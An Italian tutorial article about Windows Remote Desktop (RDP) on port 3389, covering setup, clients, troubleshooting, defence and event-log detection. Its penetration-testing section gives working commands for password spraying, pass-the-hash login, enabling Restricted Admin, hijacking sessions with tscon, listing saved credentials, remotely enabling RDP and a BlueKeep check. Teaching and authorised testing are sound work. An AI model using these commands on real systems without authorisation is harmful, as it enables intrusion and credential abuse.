---
title: "RDP e porta 3389: cos'è, come si usa e si attacca"
slug: porta-3389-rdp
description: RDP è il Desktop remoto di Windows sulla porta 3389. Come attivarlo, collegarsi da PC, Mac e Linux, provarne la sicurezza e difenderlo, passo dopo passo.
image: /porta-3389-rdp.webp
draft: false
date: 2026-04-03T00:00:00.000Z
categories:
  - networking
subcategories:
  - porte
tags:
  - rdp
  - bluekeep
lastmod: 2027-01-01T00:00:00.000Z
---
RDP (Remote Desktop Protocol) è il protocollo che ti fa usare un computer Windows a distanza, con la porta 3389. Qui lo attivi, ti colleghi da ogni sistema, vedi come viene attaccato in un penetration test e come chiuderlo bene.

## Cos'è RDP e a cosa serve

RDP sta per **Remote Desktop Protocol**, il protocollo di Microsoft per usare un computer a distanza. Vedi il suo schermo, muovi il mouse e apri i programmi come se fossi seduto lì davanti. In Windows la funzione si chiama **Desktop remoto**.

Lo usano i tecnici per gestire i server e chi lavora da casa per entrare nel PC dell'ufficio. Proprio per questo interessa anche a chi attacca: con una password valida ottiene un desktop completo.

![Una connessione RDP passa dalla porta 3389](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDM5MyIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7c2VxdWVuY2UmcXVvdDssIFsmcXVvdDtJbCB0dW8gUEMgfCBQQyByZW1vdG8mcXVvdDssICZxdW90OzEgJmd0OyAyIHwgUmljaGllc3RhIHN1bGxhIHBvcnRhIDMzODkmcXVvdDssICZxdW90OzIgJmd0OyAxIHwgQ2hpZWRlIG5vbWUgdXRlbnRlIGUgcGFzc3dvcmQmcXVvdDssICZxdW90OzEgJmd0OyAyIHwgVGFzdGllcmEgZSBtb3VzZSZxdW90OywgJnF1b3Q7MiAmZ3Q7IDEgfCBJbW1hZ2luZSBkZWxsbyBzY2hlcm1vJnF1b3Q7XV0iPgogIDxkZWZzPgogICAgPG1hcmtlciBpZD0iYXJyb3ciIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZmZmZmYiLz4KICAgIDwvbWFya2VyPgogICAgPG1hcmtlciBpZD0iYXJyb3dSZWQiIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZjAxMDMiLz4KICAgIDwvbWFya2VyPgogIDwvZGVmcz4KICA8cmVjdCB3aWR0aD0iNTYwIiBoZWlnaHQ9IjM5MyIgZmlsbD0iIzZiMDAwMSIvPgogIDxsaW5lIHgxPSIxNDYiIHkxPSI3NSIgeDI9IjE0NiIgeTI9IjM4MSIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjEiIHN0cm9rZS1kYXNoYXJyYXk9IjYsNCIvPgogIDxsaW5lIHgxPSI0MTQiIHkxPSI3NSIgeDI9IjQxNCIgeTI9IjM4MSIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjEiIHN0cm9rZS1kYXNoYXJyYXk9IjYsNCIvPgogIDxyZWN0IHg9IjEzNy42MSIgeT0iODkiIHdpZHRoPSIyODQuNzgiIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMjgwIiB5PSIxMTEiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjEuIFJpY2hpZXN0YSBzdWxsYSBwb3J0YSAzMzg5PC90ZXh0PgogIDxsaW5lIHgxPSIxNDYiIHkxPSIxMzgiIHgyPSI0MTAiIHkyPSIxMzgiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjExMC42NDYiIHk9IjE2MiIgd2lkdGg9IjMzOC43MDgiIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMjgwIiB5PSIxODQiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjIuIENoaWVkZSBub21lIHV0ZW50ZSBlIHBhc3N3b3JkPC90ZXh0PgogIDxsaW5lIHgxPSI0MTQiIHkxPSIyMTEiIHgyPSIxNTAiIHkyPSIyMTEiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjE3Ni4xMyIgeT0iMjM1IiB3aWR0aD0iMjA3Ljc0IiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMjU3IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj4zLiBUYXN0aWVyYSBlIG1vdXNlPC90ZXh0PgogIDxsaW5lIHgxPSIxNDYiIHkxPSIyODQiIHgyPSI0MTAiIHkyPSIyODQiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjE0NC41NDMiIHk9IjMwOCIgd2lkdGg9IjI3MC45MTMiIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMjgwIiB5PSIzMzAiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjQuIEltbWFnaW5lIGRlbGxvIHNjaGVybW88L3RleHQ+CiAgPGxpbmUgeDE9IjQxNCIgeTE9IjM1NyIgeDI9IjE1MCIgeTI9IjM1NyIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iMjAiIHk9IjI0IiB3aWR0aD0iMjUyIiBoZWlnaHQ9IjUxIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIxNDYiIHk9IjU2LjUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPklsIHR1byBQQzwvdGV4dD4KICA8cmVjdCB4PSIyODgiIHk9IjI0IiB3aWR0aD0iMjUyIiBoZWlnaHQ9IjUxIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSI0MTQiIHk9IjU2LjUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPlBDIHJlbW90bzwvdGV4dD4KPC9zdmc+Cg==)

## Porta RDP: 3389 TCP e UDP

La porta predefinita è la **3389**. TCP apre la connessione e basta da solo. UDP, se è disponibile, rende l'immagine più fluida.

Su Internet molti la spostano su un altro numero, per esempio [la 33389](/articoli/porta-33389-rdp-alternate/): riduce il rumore dei bot, ma una scansione la trova comunque.

## Come attivare RDP su Windows 11 e 10

Il PC a cui vuoi collegarti deve avere **Windows Pro** o una versione per aziende. Quello da cui ti colleghi può avere qualsiasi edizione, anche Home.

1. Apri **Impostazioni → Sistema → Desktop remoto**.
2. Attiva la voce e premi **Conferma**.
3. Segna il nome del PC che compare nella pagina.
4. Scegli quali utenti possono entrare. Gli amministratori possono già farlo.

> Non aprire la porta 3389 sul router di casa per raggiungere il PC da fuori. Usa prima una VPN, poi Desktop remoto.

### RDP Wrapper su Windows Home: conviene?

**RDP Wrapper** è un programma non ufficiale che prova ad abilitare Desktop remoto sulle edizioni Home. Non te lo consiglio: l'ultima versione pubblicata è del 2017, può smettere di funzionare dopo un aggiornamento di Windows e alcuni antivirus lo rimuovono. Meglio passare a Windows Pro o usare un altro programma di controllo remoto.

## Come collegarsi con RDP da Windows, Mac e Linux

| Da dove ti colleghi | Che cosa usare |
| --- | --- |
| Windows | **Connessione Desktop remoto**, già installata: cerca `mstsc` |
| Mac, iPhone e iPad | **Windows App** di Microsoft |
| Android | **Remote Desktop** di Microsoft |
| Linux | FreeRDP oppure Remmina |

Su Windows puoi aprirlo anche dal terminale. Se la porta è diversa, scrivila dopo i due punti:

```bash
# Computer Windows (serve Windows Pro)
mstsc /v:192.168.56.20
# Porta diversa da 3389
mstsc /v:192.168.56.20:3390
```

Su Linux, con FreeRDP:

```bash
# Kali e Ubuntu
sudo apt install freerdp2-x11
xfreerdp /v:192.168.56.20 /u:alice /p:'Spring2027!' /cert:tofu
```

`/cert:tofu` accetta il certificato la prima volta e ti avvisa se in seguito cambia. Nelle guide trovi spesso `/cert:ignore`: toglie ogni avviso, quindi usalo solo in laboratorio.

### Programmi gratis per RDP

| Programma | A che cosa serve |
| --- | --- |
| **Remote Desktop Connection Manager** | Di Microsoft, per Windows: tiene in ordine molti server |
| **Remmina** | Su Linux, apre RDP, VNC e SSH da una sola finestra |
| **Apache Guacamole** | Apre RDP dentro il browser, passando da un tuo server |
| **Chrome Remote Desktop** | È di Google e **non usa RDP** né la porta 3389. Comodo anche dal telefono e su Windows Home |

**Ctrl+Alt+Canc** agisce sul tuo computer, non su quello remoto. Da Windows, dentro la sessione, premi **Ctrl+Alt+Fine**.

### RDP su Ubuntu: collegarsi a un PC Linux

Succede anche il contrario: puoi entrare con RDP in un computer Linux. Installa il server **xrdp** con `sudo apt install xrdp`, serve un ambiente grafico già presente. Poi ti colleghi da Windows come a un altro PC.

### Trasferire file con RDP

Il modo più rapido è copiare e incollare. Per i file grandi collega una cartella del tuo PC: nella sessione appare come un disco.

```bash
# Collega la cartella locale tools: nella sessione appare come disco
xfreerdp /v:192.168.56.20 /u:alice /p:'Spring2027!' /drive:tools,/home/kali/tools +clipboard
```

Da Windows trovi la stessa cosa in **Mostra opzioni → Risorse locali → Altro → Unità**. Fallo solo con computer di cui ti fidi: chi controlla quello remoto può leggere la cartella che hai collegato.

## Cambiare la porta RDP

Leggi prima il numero in uso, da PowerShell come amministratore:

```bash
Get-ItemProperty -Path 'HKLM:\SYSTEM\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp' -Name 'PortNumber'
```

Poi scegli quello nuovo e aprilo nel firewall:

```bash
$port = 3390
Set-ItemProperty -Path 'HKLM:\SYSTEM\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp' -Name 'PortNumber' -Value $port
New-NetFirewallRule -DisplayName 'RDP TCP 3390' -Direction Inbound -Protocol TCP -LocalPort $port -Action Allow
New-NetFirewallRule -DisplayName 'RDP UDP 3390' -Direction Inbound -Protocol UDP -LocalPort $port -Action Allow
```

Riavvia il PC e collegati aggiungendo la porta. Cambiare numero **non è una difesa**: serve solo a ricevere meno tentativi automatici.

## File RDP: che cosa sono e quando sono pericolosi

Un file `.rdp` contiene le impostazioni di una connessione: indirizzo, utente, schermo, dischi da condividere. Con un doppio clic ti colleghi.

È anche un trucco usato nel phishing. Ti arriva un file `.rdp` per email, lo apri e il tuo PC si collega al server di chi attacca, **condividendo dischi e appunti**. Da aprile 2026 Windows mostra una finestra di avviso e lascia spente le condivisioni: accendi solo quelle che ti servono.

Se i file li distribuisci tu, firmali. Il primo comando prova la firma, il secondo la scrive nel file:

```bash
rdpsign /sha256 CERTIFICATE_THUMBPRINT /l office.rdp
rdpsign /sha256 CERTIFICATE_THUMBPRINT office.rdp
```

La firma dice chi ha creato il file. Non dice che il server sia sicuro.

## RDP, VNC, RDS e VPN: le differenze

| Nome | Che cos'è | Quando serve |
| --- | --- | --- |
| **RDP** | Il protocollo di Microsoft per usare un PC a distanza | Lavorare su Windows |
| **RDS** | Le funzioni di Windows Server che danno desktop e programmi a molte persone. Usa RDP | Aziende con tanti utenti |
| [VNC](/articoli/porta-5900-vnc/) | Mostra lo schermo di quasi ogni sistema | Assistenza a chi è davanti al PC |
| **VPN** | Collega il tuo PC a una rete, non a uno schermo | Raggiungere l'ufficio prima di usare RDP |

## RDP non funziona: cosa controllare

Sul computer remoto, da un prompt come amministratore:

```bash
# 0 = Desktop remoto attivo, 1 = spento
reg query "HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections
# La riga rdp-tcp deve essere in ascolto
qwinsta
# Quale processo usa la porta
netstat -ano | findstr ":3389"
```

| Problema | Causa probabile | Che cosa fare |
| --- | --- | --- |
| La connessione scade | Firewall, PC spento o indirizzo sbagliato | Controlla che la porta risponda dalla stessa rete |
| Errore `0x204` da Mac o telefono | Il PC remoto non risponde | Guarda che Desktop remoto sia attivo e che il firewall lo lasci passare |
| `fDenyTSConnections` torna a 1 | Un criterio di gruppo lo riscrive | Cambia il criterio, non il registro |
| `rdp-tcp` non è in ascolto | Il servizio TermService è fermo | Riavvialo |
| Password rifiutata | Utente non autorizzato o password vuota | Aggiungilo agli utenti di Desktop remoto |

## RDP in un penetration test: la porta 3389

Il primo passo è capire che cosa c'è dietro la porta e quali metodi di accesso accetta:

```bash
nmap -Pn -sV -p 3389 --script rdp-enum-encryption,rdp-ntlm-info 192.168.56.20
```

```text
PORT     STATE SERVICE       VERSION
3389/tcp open  ms-wbt-server xrdp
| rdp-enum-encryption: 
|   Security layer
|     CredSSP (NLA): SUCCESS
|     CredSSP with Early User Auth: SUCCESS
|     Native RDP: SUCCESS
|     RDSTLS: SUCCESS
|     SSL: SUCCESS
|   RDP Encryption level: High
|     128-bit RC4: SUCCESS
|_  RDP Protocol Version:  RDP 5.x, 6.x, 7.x, or 8.x server
```

È il risultato di un nostro server di prova Linux. **NLA** (autenticazione prima del desktop) c'è, ma c'è anche **Native RDP**, il metodo vecchio: questo server accetta entrambi. Se vedi solo CredSSP, NLA è obbligatorio. Su Windows lo script `rdp-ntlm-info` può aggiungere nome del computer, dominio e versione, senza password.

### Provare le password senza farsi ingannare

Nel laboratorio abbiamo dato a [Hydra](/articoli/hydra/) tre password per l'utente `prova`. Solo la terza era giusta.

```bash
hydra -t 1 -l prova -P passwords.txt rdp://192.168.56.20
```

```text
[WARNING] the rdp module is experimental. Please test, report - and if possible, fix.
[3389][rdp] host: 127.0.0.1   login: prova   password: sbagliata1
1 of 1 target successfully completed, 1 valid password found
```

Hydra ha indicato come valida `sbagliata1`, che era **sbagliata**. Il suo modulo RDP è sperimentale e con questo server si confonde. Regola semplice: un risultato vale solo dopo un vero accesso.

In un dominio Windows conviene provare **una password su molti utenti**, così non blocchi gli account:

```bash
# Una sola password su tanti utenti
nxc rdp 192.168.56.0/24 -u users.txt -p 'Spring2027!' --continue-on-success
# Coppie già note: prima riga con prima riga
nxc rdp 192.168.56.0/24 -u users.txt -p passwords.txt --no-bruteforce
```

Prima chiedi la regola di blocco degli account: dopo quanti errori scatta e per quanto tempo. Quando trovi credenziali valide, NetExec può salvare un'immagine dello schermo come prova:

```bash
# Schermo dopo il login
nxc rdp 192.168.56.20 -u alice -p 'Spring2027!' --screenshot --screentime 5
```

### Entrare con l'hash: Restricted Admin

Di solito RDP vuole la password vera. Se sul computer è attiva la modalità **Restricted Admin**, basta l'hash NTLM di un amministratore. È un [pass the hash](/articoli/pass-the-hash/) con il desktop:

```bash
xfreerdp /v:192.168.56.20 /u:administrator /pth:8846f7eaee8fb117ad06bdd830b7586c
```

Se è spenta e hai già un altro accesso da amministratore, il valore da cambiare è questo. Segnalo nel report e riportalo com'era alla fine:

```bash
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v DisableRestrictedAdmin /d 0 /t REG_DWORD
```

### RDP hijacking: prendere la sessione di un altro

Chi chiude la finestra senza uscire lascia la sessione aperta. Con i permessi di **SYSTEM** puoi riprenderla **senza la sua password**:

```bash
# Chi è collegato e con quale ID
query session
# Da SYSTEM: porta la sessione 2 dentro la tua
tscon 2 /dest:rdp-tcp#5
```

Se in quella lista c'è un amministratore di dominio, hai trovato una strada verso tutta la rete. Le sue credenziali possono essere ancora in memoria, dove le legge [Mimikatz](/articoli/mimikatz/).

### Credenziali salvate e file dimenticati

Dopo un accesso, guarda che cosa ha salvato l'utente:

```bash
# Credenziali salvate dall'utente
cmdkey /list
# File di connessione nelle cartelle degli utenti
dir C:\Users\*.rdp /s /b
```

`cmdkey` mostra i nomi dei server e degli utenti, non le password. Ti dice però dove andare dopo.

### BlueKeep: controllare CVE-2019-0708

**BlueKeep** permette di eseguire codice senza password. Colpisce Windows XP, Vista, 7, Server 2003, 2008 e 2008 R2 non aggiornati. Windows 8, Server 2012 e le versioni dopo non ne soffrono. Questo modulo controlla soltanto:

```bash
msfconsole -q
use auxiliary/scanner/rdp/cve_2019_0708_bluekeep
set RHOSTS 192.168.56.20
run
```

Fermati al controllo. L'exploit può bloccare il server con una schermata blu: provalo solo se il cliente lo ha chiesto per iscritto.

### Raggiungere RDP dentro una rete

Spesso la 3389 è chiusa da fuori e aperta all'interno. Se hai un accesso SSH a una macchina in mezzo, crea un tunnel:

```bash
ssh -L 13389:10.10.20.5:3389 alice@192.168.56.10
xfreerdp /v:127.0.0.1:13389 /u:bob
```

Da lì parte il [movimento laterale](/articoli/lateral-movement/): si passa da un computer all'altro con credenziali valide. Se hai un terminale da amministratore ma RDP è spento, questi comandi lo accendono:

```bash
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f
netsh advfirewall firewall set rule group="@FirewallAPI.dll,-28752" new enable=Yes
```

È una modifica ben visibile. Se ti basta un terminale, [WinRM](/articoli/porta-5985-winrm/) fa meno rumore.

### Sticky Keys: la porta di servizio nella schermata di accesso

Premendo Maiusc cinque volte Windows apre `sethc.exe`. Chi è già amministratore può far partire al suo posto il prompt dei comandi, con i permessi di SYSTEM e prima del login. È un modo noto per **rientrare in seguito**. Controlla se qualcuno lo ha fatto:

```bash
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe"
```

Se compare un valore `Debugger`, qualcuno ha deviato quel programma. Controlla anche che `sethc.exe` sia ancora il file firmato da Microsoft.

## Riconoscere un attacco RDP nei log

| Evento | Che cosa significa | Quando preoccuparsi |
| --- | --- | --- |
| **4624** tipo 10 | Accesso con Desktop remoto riuscito | Orario o indirizzo insoliti |
| **4625** | Accesso fallito | Tanti errori in pochi minuti. Con NLA può comparire il tipo 3 |
| **4778** | Sessione ripresa | Riconnessione senza un nuovo accesso |
| **4779** | Sessione scollegata | Utile per ricostruire i tempi |

```bash
# Accessi RDP riusciti: ora, utente, indirizzo di chi entra
Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4624} -MaxEvents 2000 |
  Where-Object { $_.Properties[8].Value -eq 10 } |
  Select-Object TimeCreated, @{n='User';e={$_.Properties[5].Value}}, @{n='IP';e={$_.Properties[18].Value}}
# Accessi falliti contati per indirizzo
Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4625} -MaxEvents 2000 |
  Group-Object { $_.Properties[19].Value } | Sort-Object Count -Descending
```

Il segnale più chiaro è la sequenza: molti **4625** dallo stesso indirizzo e poi un **4624** riuscito. Il registro di Terminal Services conserva anche collegamenti e disconnessioni:

```bash
Get-WinEvent -LogName 'Microsoft-Windows-TerminalServices-LocalSessionManager/Operational' -MaxEvents 20 |
  Select-Object TimeCreated, Id, Message
```

## Come difendersi: mettere in sicurezza RDP

- **Mai la 3389 su Internet.** Passa da una VPN o da un gateway di Desktop remoto.
- **Secondo fattore** (MFA) per ogni accesso da fuori.
- **NLA obbligatorio**, così il desktop si apre solo dopo il login.
- **Pochi utenti** nel gruppo Remote Desktop Users. Controllalo ogni mese.
- **Blocco degli account** dopo alcuni errori, e password diverse per ogni amministratore locale.
- **Sessioni scollegate chiuse** in automatico dopo un tempo breve: fermano il furto di sessione.
- **Firewall**: la porta risponde solo agli indirizzi di chi amministra.
- **Aggiornamenti** installati, e RDP spento dove non serve.

Chi amministra server dovrebbe collegarsi con **Remote Credential Guard**: `mstsc /remoteGuard`. Le credenziali restano sul tuo PC, quindi un server compromesso non può rubarle. Funziona con Kerberos, cioè dentro un dominio.

## Domande frequenti

**RDP è sicuro?** Sì, dentro una rete protetta e aggiornata, con NLA e secondo fattore. Esposto su Internet con una sola password è uno dei bersagli preferiti.

**RDP è come una VPN?** No. RDP ti fa usare un singolo computer, una VPN ti collega a una rete. Spesso si usano insieme.

**RDP usa TCP o UDP?** Entrambi, sulla porta 3389. TCP è indispensabile, UDP migliora la fluidità.

**Chi è davanti al PC vede quello che faccio?** Di norma no: sui Windows per uso personale lo schermo locale si blocca mentre sei collegato.

**Esiste un RDP gratis?** Desktop remoto è compreso in Windows Pro. Diffida dei siti che regalano «free RDP»: sono server di altri, e chi li gestisce può vedere password e file.

## Fonti

- [Microsoft: usare Desktop remoto](https://support.microsoft.com/en-us/windows/how-to-use-remote-desktop-5fe128d5-8fb1-7a23-3b8a-41e636865e8c)
- [Microsoft: cambiare la porta di Desktop remoto](https://learn.microsoft.com/en-us/windows-server/remote/remote-desktop-services/clients/change-listening-port)
- [Microsoft: risolvere i problemi di Desktop remoto](https://learn.microsoft.com/en-us/troubleshoot/windows-server/remote/rdp-error-general-troubleshooting)
